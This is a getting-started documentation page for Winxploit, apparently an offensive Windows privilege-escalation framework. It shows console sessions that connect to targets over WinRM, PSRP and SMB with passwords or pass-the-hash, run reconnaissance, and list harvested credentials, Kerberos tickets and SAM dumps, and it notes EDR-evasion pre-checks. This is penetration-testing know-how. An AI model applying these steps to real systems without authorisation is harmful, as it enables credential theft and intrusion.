---
layout: default
title: Getting Started
---

# Getting Started

[Back to Home](./)

This guide walks you through launching Winxploit for the first time, understanding the console interface, connecting to a target, and running your first module.

---

## Launching Winxploit

Start the framework by running:

```bash
winxploit
```

You will be greeted by the Winxploit banner and dropped into the interactive console:

```
 __        ___            _       _ _
 \ \      / (_)_ __ __  _| |_ __ | | | ___  (_) |_
  \ \ /\ / /| | '_ \\ \/ / | '_ \| | |/ _ \ | | __|
   \ V  V / | | | | |>  <| | |_) | | | (_) || | |_
    \_/\_/  |_|_| |_/_/\_\_| .__/|_|_|\___/ |_|\__|
                           |_|
        Windows Privilege Escalation Framework
            D4RK V0RT3X | Hackchive Labs

    [*] 160+ modules | 8 transports | OPSEC engine
    [*] Workspace: default

winxploit >
```

---

## CLI Flags

Winxploit supports several command-line flags for customizing startup behavior.

| Flag | Long Form | Description |
|---|---|---|
| `-w` | `--workspace` | Start in a specific workspace |
| `-q` | `--quiet` | Suppress the banner and startup messages |
| `-v` | `--verbose` | Enable verbose/debug output |
| `-x` | `--execute` | Execute a command and continue (can be repeated) |
| `-r` | `--resource` | Execute commands from a resource file |
| `--no-colour` | `--no-color` | Disable colored output |
| `--db` | `--database` | Specify database connection URL |
| `--api` | | Start the REST API server on launch |
| `--version` | | Print version and exit |

### Examples

```bash
# Start in a specific workspace
winxploit -w client_engagement

# Execute commands non-interactively
winxploit -q -x "use recon/systeminfo/profiler" -x "show options" -x "exit"

# Run from a resource file
winxploit -r engagement_script.rc

# Quiet mode with verbose logging
winxploit -q -v -w pentest_01

# Disable colors for piping output
winxploit --no-colour -x "show modules" -x "exit" > modules.txt
```

---

## Understanding the Console Prompt

The Winxploit console prompt changes to reflect your current context:

```bash
# Default prompt - no module selected
winxploit >

# Module selected
winxploit recon(profiler) >

# Transport module selected
winxploit transport(winrm) >

# Active session indicator
winxploit [S:3] >

# Module selected with active session
winxploit [S:3] escalation(sweet_potato) >
```

The prompt always tells you:
- **Active session count** in brackets when sessions exist (e.g., `[S:3]` means 3 active sessions)
- **Module category and name** in parentheses when a module is loaded
- **Workspace name** is shown in the banner at startup

---

## Workspaces

Workspaces provide fully isolated environments for separate engagements. Each workspace maintains its own sessions, credentials, hosts, loot, and artifacts. In v1.1.0, workspace isolation has been strengthened to ensure complete data separation between engagements, including OPSEC artifact tracking and report generation.

### Create a Workspace

```bash
winxploit > workspace -a client_pentest
[+] Workspace 'client_pentest' created
[*] Switched to workspace: client_pentest
```

### List Workspaces

```bash
winxploit > workspace
[*] Workspaces:
    - default
    - client_pentest (active)
    - lab_testing
```

### Switch Workspace

```bash
winxploit > workspace client_pentest
[*] Switched to workspace: client_pentest
```

### Rename a Workspace

```bash
winxploit > workspace -r client_pentest client_engagement_q4
[+] Workspace renamed: client_pentest -> client_engagement_q4
```

### Delete a Workspace

```bash
winxploit > workspace -d lab_testing
[!] WARNING: This will delete all data in workspace 'lab_testing'
[?] Are you sure? [y/N]: y
[+] Workspace 'lab_testing' deleted
```

---

## First Connection to a Target

Before running any attack modules, you need to establish a session with a target. Winxploit supports multiple transport protocols. Here are the most common connection methods.

### WinRM (Windows Remote Management)

WinRM is the most common transport for Windows targets. It requires port 5985 (HTTP) or 5986 (HTTPS) to be open and the user to be a local administrator or member of the "Remote Management Users" group.

```bash
winxploit > use transport/winrm
winxploit transport(winrm) > show options

Module options (transport/winrm):

  Name       Current  Required  Description
  ----       -------  --------  -----------
  RHOSTS                yes     Target host(s)
  RPORT      5985      yes     Target port
  USERNAME              yes     Username for authentication
  PASSWORD              no      Password for authentication
  NTLM_HASH            no      NTLM hash for pass-the-hash
  DOMAIN               no      Domain for authentication
  SSL        false     yes     Use SSL/TLS (port 5986)
  TIMEOUT    30        yes     Connection timeout in seconds

winxploit transport(winrm) > set RHOSTS 10.10.10.50
winxploit transport(winrm) > set USERNAME administrator
winxploit transport(winrm) > set PASSWORD P@ssw0rd!
winxploit transport(winrm) > run

[*] Connecting to 10.10.10.50:5985 via WinRM...
[+] Session 1 opened (WinRM) -> 10.10.10.50 as CORP\administrator
```

### PSRP (PowerShell Remoting Protocol)

PSRP is ideal when the target user is not a local administrator but is a member of "Remote Management Users". It provides PowerShell-native remoting.

```bash
winxploit > use transport/psrp
winxploit transport(psrp) > set RHOSTS 10.10.10.50
winxploit transport(psrp) > set USERNAME svc_backup
winxploit transport(psrp) > set PASSWORD BackupPass123!
winxploit transport(psrp) > run

[*] Connecting to 10.10.10.50:5985 via PSRP...
[+] Session 1 opened (PSRP) -> 10.10.10.50 as CORP\svc_backup
```

### SMB (Server Message Block)

SMB transport uses named pipes over port 445. It is widely available on Windows targets and does not require WinRM to be enabled.

```bash
winxploit > use transport/smb
winxploit transport(smb) > set RHOSTS 10.10.10.50
winxploit transport(smb) > set USERNAME admin
winxploit transport(smb) > set PASSWORD P@ssw0rd!
winxploit transport(smb) > run

[*] Connecting to 10.10.10.50:445 via SMB...
[+] Session 1 opened (SMB) -> 10.10.10.50 as CORP\admin
```

### Pass-the-Hash

Any transport that supports NTLM authentication can use pass-the-hash instead of a plaintext password:

```bash
winxploit > use transport/winrm
winxploit transport(winrm) > set RHOSTS 10.10.10.50
winxploit transport(winrm) > set USERNAME administrator
winxploit transport(winrm) > set NTLM_HASH aad3b435b51404eeaad3b435b51404ee:2b576acbe6bcfda7294d6bd18041b8fe
winxploit transport(winrm) > run

[*] Connecting to 10.10.10.50:5985 via WinRM (PTH)...
[+] Session 1 opened (WinRM) -> 10.10.10.50 as CORP\administrator
```

---

## Running Your First Module

With an active session, you can now run modules against the target.

### Step 1: Select a Module

```bash
winxploit > use recon/systeminfo/profiler
winxploit recon(profiler) >
```

### Step 2: View Options

```bash
winxploit recon(profiler) > show options

Module options (recon/systeminfo/profiler):

  Name       Current  Required  Description
  ----       -------  --------  -----------
  SESSION              yes     Session to run module on
  OUTPUT     table     no      Output format (table, json, csv)
```

### Step 3: Set Options

```bash
winxploit recon(profiler) > set SESSION 1
```

### Step 4: Run the Module

```bash
winxploit recon(profiler) > run

[*] Running system profiler on session 1 (10.10.10.50)...

[+] System Information:
    Hostname:       DC01
    Domain:         corp.local
    OS:             Windows Server 2019 (Build 17763)
    Architecture:   x64
    Hotfixes:       KB5021237, KB5022286 (12 total)
    AV/EDR:         Windows Defender (Running)
    .NET Versions:  4.0, 4.8
    PowerShell:     5.1.17763.4644
    Privileges:     SeBackupPrivilege, SeRestorePrivilege, SeImpersonatePrivilege
    Local Admin:    No
    UAC Level:      Default (ConsentPromptBehaviorAdmin = 5)

[+] Profiler complete. Results saved to workspace.
```

---

## Viewing Results

### Sessions

```bash
winxploit > sessions

Active Sessions:
  ID  Transport  Target        User               Arch  Opened
  --  ---------  ------        ----               ----  ------
  1   WinRM      10.10.10.50   CORP\administrator x64   2 min ago
  2   SMB        10.10.10.51   CORP\svc_backup    x64   30 sec ago
```

### Credentials

```bash
winxploit > creds

Stored Credentials:
  ID  Type      Username             Hash/Password         Source    Host
  --  ----      --------             -------------         ------   ----
  1   Password  CORP\administrator   P@ssw0rd!             Manual   10.10.10.50
  2   NTLM      CORP\krbtgt          aad3b435b5...:7c3e..  DCSync  10.10.10.50
  3   Password  CORP\svc_sql         Sqlp@ss2024           Kerberoast  -
```

### Hosts

```bash
winxploit > hosts

Known Hosts:
  ID  Address       Hostname  OS                         Sessions  Creds
  --  -------       --------  --                         --------  -----
  1   10.10.10.50   DC01      Windows Server 2019        2         3
  2   10.10.10.51   WEB01     Windows Server 2022        1         0
```

### Loot

```bash
winxploit > loot

Collected Loot:
  ID  Type       Description              Host          Path
  --  ----       -----------              ----          ----
  1   Hashes     SAM database dump        10.10.10.50   loot/sam_dump_01.txt
  2   Tickets    Kerberos TGT             10.10.10.50   loot/krbtgt.kirbi
  3   File       web.config (passwords)   10.10.10.51   loot/web_config_01.xml
```

---

## Defense Pre-Checks

Before running modules, Winxploit v1.1.0 can automatically perform defense pre-checks to detect security controls on the target. This includes identifying EDR products (CrowdStrike, SentinelOne, Carbon Black), checking ASR rules, AppLocker/WDAC policies, Credential Guard status, PPL protection, and Constrained Language Mode. These checks are integrated into the OPSEC engine and run automatically based on your OPSEC profile. See the [OPSEC Engine](opsec) page for details.

---

## Next Steps

- [Commands Reference](commands) -- Learn every available console command
- [Transports](transports) -- Deep dive into transport protocols
- [Modules](modules) -- Browse all 160+ modules
- [Attack Workflows](attack-workflows) -- Follow step-by-step attack chains
- [OPSEC Engine](opsec) -- Configure operational security profiles

---

[Back to Home](./) | [Previous: Installation](installation) | [Next: Commands](commands)
